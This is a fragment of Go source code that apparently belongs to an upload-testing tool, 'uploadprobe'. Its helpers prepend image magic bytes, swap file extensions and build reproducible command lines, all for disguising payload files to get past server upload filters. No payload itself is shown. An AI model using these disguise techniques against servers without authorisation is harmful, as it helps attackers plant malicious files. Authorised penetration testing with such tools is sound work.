func magicBytes(t string) []byte {
	switch strings.ToLower(t) {
	case "gif":
		return []byte("GIF89a")
	case "png":
		return []byte{0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A}
	case "jpg", "jpeg":
		return []byte{0xFF, 0xD8, 0xFF, 0xE0}
	default:
		return []byte(t)
	}
}

func normExt(e string) string {
	if e == "" {
		return ""
	}
	if strings.HasPrefix(e, ".") {
		return e
	}
	return "." + e
}

func trocarExt(base, ext string) string {
	base = strings.TrimSuffix(base, filepath.Ext(base))
	return base + normExt(ext)
}

func nomeFinal(o *options, p Payload, ext string) string {
	if p.NomeFixo != "" {
		return p.NomeFixo
	}
	nome := nomeAlvo(o, ext, p.Ext)
	if p.ExtFixa && filepath.Ext(nome) == "" {
		return nome + p.Ext
	}
	return nome
}

func nomeAlvo(o *options, ext, extPayload string) string {
	usar := primeiro(normExt(ext), normExt(extPayload))
	if o.name == "" {
		return nomeBase + usar
	}
	if usar == "" || (ext == "" && !o.sweep) {
		return o.name
	}
	return trocarExt(o.name, usar)
}

func comandoRepro(o *options, nome string) string {
	var b strings.Builder
	b.WriteString("uploadprobe -u " + shellQuote(o.url) + " -field " + o.field)
	if o.filePath != "" {
		b.WriteString(" -file " + shellQuote(o.filePath))
	} else {
		b.WriteString(" -payload " + o.payload)
	}
	b.WriteString(" -name " + shellQuote(nome))
	for _, f := range o.forms {
		b.WriteString(" -form " + shellQuote(f))
	}
	if o.checkURL != "" {
		b.WriteString(" -check " + shellQuote(o.checkURL))
	}
	return b.String()
}

func shellQuote(s string) string {
	if s == "" {
		return "''"
	}
	if strings.IndexFunc(s, func(r rune) bool {
		return r == ' ' || r == '\'' || r == '"' || r == '&' || r == ';' || r == '?' || r == '$'
	}) < 0 {
		return s
	}
	return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'"
}

func primeiro(vs ...string) string {
	for _, v := range vs {
		if v != "" {
			return v
		}
	}
	return ""
}

func firstOr(s []string, d string) string {
	if len(s) > 0 {
		return s[0]
	}
	return d
}
